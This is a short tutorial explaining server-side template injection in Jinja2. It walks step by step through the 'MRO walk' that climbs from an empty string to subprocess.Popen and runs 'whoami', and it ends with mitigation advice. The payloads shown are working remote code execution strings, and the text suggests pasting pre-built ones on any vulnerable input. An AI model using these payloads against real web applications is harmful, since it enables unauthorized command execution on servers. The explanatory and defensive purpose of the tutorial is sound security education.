# RCE in Python (Jinja2)

Achieving RCE in Python via SSTI involves escaping the restricted "sandbox" of the template engine to access the underlying operating system. This relies on Python's Object-Oriented nature.

**The Exploit (The MRO Walk):**
In Python, everything is an object. Hackers use a technique called the "Method Resolution Order" (MRO) walk to climb up the object tree and find dangerous system modules.

1.  **Start with an empty string:** `{{ "" }}`
2.  **Get its class:** `{{ "".__class__ }}` (Returns `<class 'str'>`)
3.  **Get the master base class (object):** `{{ "".__class__.__mro__[1] }}` (Returns `<class 'object'>`)
4.  **List all subclasses of the master object:** `{{ "".__class__.__mro__[1].__subclasses__() }}`
    *(This returns a massive list of every single class loaded into the Python environment!)*
5.  **Find the 'subprocess' or 'os' module:** The hacker writes a script to search that massive list for a class that can execute OS commands (like `<class 'subprocess.Popen'>`). Let's say it's at index `400`.
6.  **Execute the command:**
    `{{ "".__class__.__mro__[1].__subclasses__()[400]('whoami',shell=True,stdout=-1).communicate()[0] }}`

The template engine evaluates this massive string of Python logic, grabs the `subprocess` module, executes `whoami`, and prints the output to the webpage.

**Where to Look (Golden Points):**
*   **The Payload:** The Jinja2 RCE payload looks terrifying, but it's just a predictable path. If you see an injection point that processes `{{ 7*7 }}`, you simply paste a pre-built MRO payload from a site like HackTricks to instantly gain RCE.

<br>

# Prevention / Mitigation
*   **Logic-Less Templates:** If users need to customize templates (e.g., email builders), use logic-less engines like Mustache that physically cannot execute code.
*   **Strict Sandboxing:** If you must use a powerful engine (like Jinja2 or Twig), enable its strict Sandbox mode to disable access to underlying system variables and dangerous functions.
*   **Never Build Templates from Input:** Pass user input as *data variables* into an existing template file. Never concatenate user input directly into the *structure* of the template string before rendering.
